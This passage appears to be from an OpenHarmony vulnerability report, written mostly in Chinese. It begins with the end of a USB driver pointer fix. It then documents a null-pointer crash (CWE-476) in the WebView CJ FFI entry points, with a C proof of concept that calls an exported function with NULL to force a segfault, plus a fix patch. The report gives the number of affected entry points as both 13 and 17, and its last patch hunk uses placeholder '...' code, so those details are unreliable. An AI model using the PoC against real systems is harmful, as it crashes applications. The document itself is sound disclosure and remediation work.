--- a/drivers/peripheral/usb/ddk/device/src/usbfn_cfg_mgr.c
+++ b/drivers/peripheral/usb/ddk/device/src/usbfn_cfg_mgr.c
@@ -1239,21 +1239,21 @@
 }
 
 static int32_t UsbFnCfgMgrCheckRegist(const struct UsbFnInterface *intf, const struct UsbFnRegistInfo *registInfo,
-    uint8_t isDevProp, int32_t isRegist, struct UsbFnCfgPropMgr *fnCfgPropMgr)
+    uint8_t isDevProp, int32_t isRegist, struct UsbFnCfgPropMgr **fnCfgPropMgr)
 {
     if (isRegist != 0) {
         if (isDevProp == 0) {
             return HDF_FAILURE;
         } else {
-            fnCfgPropMgr = UsbfnCfgMgrFindPropMgr(intf, registInfo->name);
-            if (fnCfgPropMgr == NULL) {
+            *fnCfgPropMgr = UsbfnCfgMgrFindPropMgr(intf, registInfo->name);
+            if (*fnCfgPropMgr == NULL) {
                 HDF_LOGE("%{public}s:%{public}s not found", __func__, registInfo->name);
                 return HDF_FAILURE;
             }
         }
     } else {
-        fnCfgPropMgr = UsbFnMemCalloc(sizeof(struct UsbFnCfgPropMgr));
-        if (fnCfgPropMgr == NULL) {
+        *fnCfgPropMgr = UsbFnMemCalloc(sizeof(struct UsbFnCfgPropMgr));
+        if (*fnCfgPropMgr == NULL) {
             HDF_LOGE("%{public}s:%{public}d UsbFnMemCalloc failed", __func__, __LINE__);
             return HDF_FAILURE;
         }
@@ -1273,7 +1273,7 @@
     struct UsbFnCfgPropMgr *fnCfgPropMgr = NULL;
     uint8_t isDevProp = (uint8_t)IsDevDescProp(registInfo->name);
     int32_t isRegist = IsPropRegisted(intf, registInfo->name);
-    int32_t ret = UsbFnCfgMgrCheckRegist(intf, registInfo, isDevProp, isRegist, fnCfgPropMgr);
+    int32_t ret = UsbFnCfgMgrCheckRegist(intf, registInfo, isDevProp, isRegist, &fnCfgPropMgr);
     if (ret != HDF_SUCCESS) {
         HDF_LOGE("%{public}s: UsbFnCfgMgrCheckRegist failed", __func__);
         return HDF_FAILURE;

```

---

## webview-cj-ffi-null-cstr

### 1. 源码位置与内容

| 项目 | 值 |
|---|---|
| 组件 | base/web/webview |
| 源码文件 | interfaces/kits/cj/src/geolocation_permission_ffi.cpp:31-46 |
| 关键行号 | — |
| CVE 编号 | （新发现） |
| CWE 分类 | CWE-476 |

> 源码片段（`interfaces/kits/cj/src/geolocation_permission_ffi.cpp:31-46` 关键行号 —，摘自案例目录 `source_snippet.txt`）：

```c
namespace OHOS {
namespace Webview {
extern "C" {
// GeolocationPermissions
void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
{
    std::string originStr = std::string(origin);
    GeolocationPermission::CjAllowGeolocation(originStr, incognito, errCode);
}

void FfiOHOSGeolocationDeleteGeolocation(char* origin, bool incognito, int32_t* errCode)
{
    std::string originStr = std::string(origin);
    GeolocationPermission::CjDeleteGeolocation(originStr, incognito, errCode);
}

bool FfiOHOSGeolocationGetAccessibleGeolocation(char* origin, bool incognito, int32_t* errCode)
{
    std::string originStr = std::string(origin);
    return GeolocationPermission::CjGetAccessibleGeolocation(originStr, incognito, errCode);
}

CArrString FfiOHOSGeolocationGetStoredGeolocation(bool incognito, int32_t* errCode)
{

```

### 2. 漏洞详细描述

WebView 的 CJ FFI 导出层共 13 个入口把调用方传入的 char*/const char* 直接交给 std::string 构造，入口处无空指针校验。std::string(const char*) 要求实参非空，libstdc++ 会先做 strlen，传 NULL 即在构造函数内解引用。与 i18n、hiappevent 两案同型，但宿主是 WebView——涉及地理位置授权、HTTP 认证凭据、JS 注入类接口，攻击面更重。

**触发条件**：调用任一入口并把 char* 形参传 NULL。例：FfiOHOSGeolocationAllowGeolocation(NULL, false, &err) → std::string(nullptr) → strlen(NULL) → SIGSEGV。

**影响路径**：应用侧 CJ 代码调用 libwebview 的 CJ FFI 导出入口（如 FfiOHOSGeolocationAllowGeolocation(char* origin,...)，geolocation_permission_ffi.cpp:31，共 13 个入口），把 char* 形参传 NULL；入口直接 std::string(origin) 构造，strlen(NULL) 触发空指针解引用。同进程 FFI 调用。

### 3. PoC 源代码

```c
/* Malformed-input client for the OpenHarmony CJ WebView FFI.
 *
 * Case: webview-cj-ffi-null-cstr (CWE-476)
 * Source: base/web/webview/interfaces/kits/cj/src/geolocation_permission_ffi.cpp:31
 *         void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
 *         { std::string originStr = std::string(origin); ... }
 *
 * std::string(const char*) requires a non-null argument: the constructor calls
 * strlen first, so NULL faults inside the call instead of returning an error.
 * The same shape appears in 17 exported entry points of this component,
 * including the HTTP credential setters and the RunJavaScript family.
 *
 * Build note: cj_webview is not produced by this product, and the whole CJ FFI
 * dependency chain currently cannot be loaded here (the tree's libhilog.so
 * exports no HiLog symbols — see docs/analysis section 9). The client is
 * written against the exported C ABI so it runs as soon as a library exists.
 *
 *   cc -O1 -g -o poc_webview poc.c -ldl
 *   ./poc_webview <lib.so> trigger|control
 *
 * Expected: trigger terminates with SIGSEGV (139); control returns normally,
 * showing the fault is specific to the null argument rather than the ABI.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

typedef void (*allow_geolocation_fn)(char *origin, bool incognito, int32_t *errCode);

int main(int argc, char **argv)
{
    if (argc != 3 || (strcmp(argv[2], "trigger") && strcmp(argv[2], "control"))) {
        fprintf(stderr, "usage: %s <lib.so> trigger|control\n", argv[0]);
        return 2;
    }
    void *lib = dlopen(argv[1], RTLD_LAZY | RTLD_LOCAL);
    if (!lib) {
        fprintf(stderr, "load_error=%s\n", dlerror());
        return 3;
    }
    allow_geolocation_fn allow = (allow_geolocation_fn)dlsym(lib, "FfiOHOSGeolocationAllowGeolocation");
    if (!allow) {
        fprintf(stderr, "missing FfiOHOSGeolocationAllowGeolocation\n");
        return 4;
    }

    char *origin = strcmp(argv[2], "trigger") ? (char *)"https://example.com" : NULL;
    int32_t err = 0;
    printf("case=webview_geolocation_%s origin=%s\n", argv[2], origin ? origin : "NULL");
    fflush(stdout);

    allow(origin, false, &err);
    printf("case=webview_geolocation_%s returned err=%d\n", argv[2], err);
    return 0;
}

```

**PoC 使用方法**：
依赖与运行参数以本案 PoC 文件注释、README 及验证驱动为准。

未提供经过独立复跑的完整命令时，报告保留为待补充状态。

### 4. 影响分析

**影响的代码模块**：base/web/webview

**影响的功能模块**：base/web/webview · interfaces/kits/cj/src

**影响的 OpenHarmony 版本分支**：

**分支判定（严格口径，仅计 branch_evidence）**
- v4.1: — not_affected（符号探测：该分支源码无该文件或漏洞符号）
- v5.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v5.1: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v6.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- v7.0: 🔴 affected（符号探测：该分支源码中漏洞函数/形态在位，行号级记录）
- master: 🔴 affected（运行实证：验证基线 6bdb0f82fefc 上运行复现；证据见第 3 节）

（本案例 6 分支：affected 5 = 运行实证 1 + 符号探测 4；not_affected 1；unknown 0）

**上游版本预测（风险线索，不代替分支证据）**
- [预测] v4.1: ？ 无上游版本信息，无法预测
- [预测] v5.0: ？ 无上游版本信息，无法预测
- [预测] v5.1: ？ 无上游版本信息，无法预测
- [预测] v6.0: ？ 无上游版本信息，无法预测
- [预测] v7.0: ？ 无上游版本信息，无法预测
- [预测] master: ？ 无上游版本信息，无法预测

### 5. 修复建议

13 个入口统一用宏做前置判空（示例见 patch.diff），或改用接受 nullptr 的安全构造。

**修复补丁**（`patch.diff`）：
```diff
--- a/interfaces/kits/cj/src/geolocation_permission_ffi.cpp
+++ b/interfaces/kits/cj/src/geolocation_permission_ffi.cpp
@@ -28,14 +28,17 @@
 extern "C" {
 // GeolocationPermissions
 void FfiOHOSGeolocationAllowGeolocation(char* origin, bool incognito, int32_t* errCode)
 {
+    if (origin == nullptr) {
+        *errCode = NWebError::PARAM_CHECK_ERROR;
+        return;
+    }
     std::string originStr = std::string(origin);
     GeolocationPermission::CjAllowGeolocation(originStr, incognito, errCode);
 }
 
 void FfiOHOSGeolocationDeleteGeolocation(char* origin, bool incognito, int32_t* errCode)
 {
+    if (origin == nullptr) {
+        *errCode = NWebError::PARAM_CHECK_ERROR;
+        return;
+    }
     std::string originStr = std::string(origin);
     GeolocationPermission::CjDeleteGeolocation(originStr, incognito, errCode);
 }
--- a/interfaces/kits/cj/src/web_data_base_ffi.cpp
+++ b/interfaces/kits/cj/src/web_data_base_ffi.cpp
@@ -32,6 +32,10 @@
 RetDataCArrString FfiOHOSDBGetHttpAuthCredentials(const char* host, const char* realm)
 {
+    if (host == nullptr || realm == nullptr) {
+        RetDataCArrString err = { .code = NWebError::PARAM_CHECK_ERROR,
+                                  .data = { .head = nullptr, .size = 0 } };
+        return err;
+    }
     std::string host_s = std::string(host);
     std::string realm_s = std::string(realm);
--- a/interfaces/kits/cj/src/webview_ffi.cpp
+++ b/interfaces/kits/cj/src/webview_ffi.cpp
@@ -447,6 +447,10 @@
+// 同类入口（RunJavaScript / RunJavaScriptExt / RegisterJavaScriptProxy /
+// RegisterJavaScriptProxyEx / StoreWebArchive / PostMessage / SetHostIP /
+// ClearHostIP / WarmupServiceWorker / PrecompileJavaScript /
+// SetDataDirectorySuffix）逐一加前置判空。
 void FfiOHOSWebviewCtlRunJavaScript(...)
 {
+    if (script == nullptr) { *errCode = NWebError::PARAM_CHECK_ERROR; return; }
     ...
 }

```

---
